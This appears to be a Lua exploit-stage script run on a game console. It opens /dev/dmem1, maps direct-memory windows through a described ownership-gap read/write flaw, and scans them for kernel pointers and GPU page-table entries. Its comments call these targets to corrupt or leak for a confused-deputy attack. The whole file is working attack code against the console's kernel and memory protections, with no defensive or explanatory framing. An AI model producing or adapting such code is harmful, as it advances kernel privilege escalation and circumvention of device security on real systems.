-- Scan the mappable DMEM aperture (ownership-gap R/W) for confused-deputy targets:
--   (a) kernel VAs  (qword >= 0xffffffff80000000)      -> privileged struct / ptr we can corrupt or leak
--   (b) GPU-PTE-like entries (valid bit + plausible 40-bit phys page, clustered) -> GPU page table
-- Lua runs on-console: read_buffer pulls a window, the scan loops locally, only hits print back.
syscall.resolve({ getpid=20, open=5, ioctl=54, mmap=0x1dd, munmap=73, set_chicken_switches=0x283 })
local function num(x) if type(x)=="number" then return x end return x:tonumber() end
local function errs() if get_error_string then return tostring(get_error_string()) end return "?" end
local function p(...) print(string.format(...)) end
local BAD=num(uint64("0xffffffffffffffff"))
local KTOP=num(uint64("0xffffffff80000000"))
local fd

local WIN   = 0x200000      -- 2MB window
local NWIN  = 32            -- scan offset 0 .. 64MB
local CHUNK = 0x40000       -- 256KB read_buffer chunks
local ALIGN21 = 21          -- 2MB alignment -> flags (21<<24)|MAP_SHARED
local FLAGS = num(uint64("0x15000001"))

local function scan_win(base)
  local va=uint64(syscall.mmap(0,WIN,3,FLAGS,fd,uint64(base)))
  if num(va)==BAD or num(va)<=0 then return nil end  -- EPERM/unmappable
  local nz=0
  local khits={}
  local pte_valid=0            -- qwords with bit0 set and top 24 bits clear (PTE-shaped)
  for c=0,WIN-1,CHUNK do
    local s=memory.read_buffer(va+c, CHUNK)
    local n=#s
    local i=1
    while i+7<=n do
      local b1,b2,b3,b4,b5,b6,b7,b8=s:byte(i,i+7)
      if b1~=0 or b2~=0 or b3~=0 or b4~=0 or b5~=0 or b6~=0 or b7~=0 or b8~=0 then
        nz=nz+1
        -- kernel VA: top 4 bytes 0xff and byte5>=0x80
        if b8==0xff and b7==0xff and b6==0xff and b5==0xff and b4>=0x80 then
          if #khits<40 then
            local lo=b1 + b2*0x100 + b3*0x10000 + b4*0x1000000
            khits[#khits+1]=string.format("+%#x: ffffffff%08x", base+(c+i-1), lo)
          end
        end
        -- PTE-shaped: bit0 valid, bytes 7/8 zero (phys < 2^48), mid bytes set
        if (b1 % 2)==1 and b8==0 and b7==0 and (b4~=0 or b5~=0 or b6~=0) then pte_valid=pte_valid+1 end
      end
      i=i+8
    end
  end
  num(syscall.munmap(va,WIN))
  return {nz=nz,kh=khits,pte=pte_valid}
end

function main()
  p("[PT] pid=%d", num(syscall.getpid()))
  num(syscall.set_chicken_switches(1))
  local pbuf=memory.alloc(0x20); memory.write_buffer(pbuf,"/dev/dmem1\0")
  fd=num(syscall.open(pbuf,2))
  if num(fd)<0 then p("[PT] open fail %s",errs()); return end
  p("[PT] dmem1 fd=%d; scanning %d x %#x = %#x bytes", num(fd), NWIN, WIN, NWIN*WIN)
  local mapped,total_k,total_pte=0,0,0
  for w=0,NWIN-1 do
    local base=w*WIN
    local r=scan_win(base)
    if r then
      mapped=mapped+1
      total_k=total_k+#r.kh
      total_pte=total_pte+r.pte
      if r.nz>0 or #r.kh>0 or r.pte>64 then
        p("[PT] win %#010x: nz=%d kVA=%d pteish=%d", base, r.nz, #r.kh, r.pte)
        for _,h in ipairs(r.kh) do p("     %s", h) end
      end
    end
  end
  p("[PT] mapped %d/%d windows; total kVA hits=%d, total pteish=%d", mapped, NWIN, total_k, total_pte)
  p("[PT] done")
end
main()
